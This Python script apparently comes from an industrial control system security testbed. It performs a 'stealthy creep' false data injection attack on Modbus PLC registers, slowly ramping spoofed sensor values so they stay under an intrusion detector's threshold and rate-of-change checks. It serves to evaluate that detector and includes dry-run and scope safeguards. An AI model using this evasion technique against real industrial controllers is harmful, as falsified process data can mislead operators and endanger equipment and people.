"""Stealthy manipulation -- slowly drifts a mirrored FDIA register toward a
target value instead of jumping instantly, trying to stay inside Stage 2/3's
static thresholds and Stage 6's rate-of-change checks the whole way.
Docs/detection-design.md's attack suite table lists this explicitly:
"slow creep of a spoofed value, kept within static thresholds" -- and its
evaluation item 3 wants the deviation magnitude swept to find how far an
attacker can push before Stage 6 fires (the "stealth margin" result).

Safe: only ever writes to the FDIA-mirror registers (see
attack/fdia_inject.py, ids/bridge.py), never coil 0 -- doesn't touch the
SSR/motor.

    python attack/stealthy_creep.py --register voltage --target 15.0 --duration 20 --yes
"""
from __future__ import annotations

import argparse
import sys
import time

from lib import is_gateway_block, labelled_run, load_config, plc_client

_REGISTERS = {
    "voltage": ("hr_voltage", 10),
    "current": ("hr_current", 100),
    "rpm": ("hr_rpm", 1),
    "temp": ("hr_temp", 10),
    "power": ("hr_power", 10),
}
_STEP_HZ = 5.0  # steps/sec -- faster than ids/bridge.py's 2Hz cycle, so the creep wins each race


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--register", choices=sorted(_REGISTERS), required=True)
    p.add_argument("--target", type=float, required=True, help="fake physical-unit value to creep toward")
    p.add_argument("--duration", type=float, default=20.0, help="seconds to spend ramping from the real value to --target")
    p.add_argument("--yes", action="store_true",
                    help="actually run against the real PLC -- without this, dry-run only")
    return p.parse_args()


def creep(cfg: dict, register: str, target: float, duration: float) -> None:
    plc = cfg["plc"]
    key, scale = _REGISTERS[register]
    addr = plc[key]

    client, _ = plc_client(cfg)
    try:
        current = client.read_holding_registers(addr, count=1, device_id=plc["unit_id"])
        raw = current.registers[0]
        start = (raw - 65536 if raw > 32767 else raw) / scale

        steps = max(1, int(duration * _STEP_HZ))
        period = duration / steps
        writes = blocked = 0
        for i in range(1, steps + 1):
            value = start + (target - start) * (i / steps)
            reg_value = max(-32768, min(32767, round(value * scale)))
            result = client.write_register(addr, reg_value, device_id=plc["unit_id"])
            writes += 1
            if is_gateway_block(result):
                blocked += 1
            time.sleep(period)
    finally:
        client.close()
    landed = writes - blocked
    print(f"stealthy-creep: {register} {start:.2f} -> {target:.2f} over {duration:.1f}s ({writes} steps, "
          f"{landed} reached the PLC, {blocked} BLOCKED BY SECURITY GATEWAY)")


def main() -> int:
    args = parse_args()
    cfg = load_config()
    plc = cfg["plc"]

    if not args.yes:
        print(f"DRY RUN -- would creep {args.register} to {args.target} over {args.duration}s against "
              f"{plc['ip']}:{plc['port']}")
        print("Pass --yes to actually run this against the hardware. Never touches coil 0 / the SSR/motor.")
        return 0

    with labelled_run("stealthy_creep", params=vars(args)):
        creep(cfg, args.register, args.target, args.duration)
    return 0


if __name__ == "__main__":
    sys.exit(main())
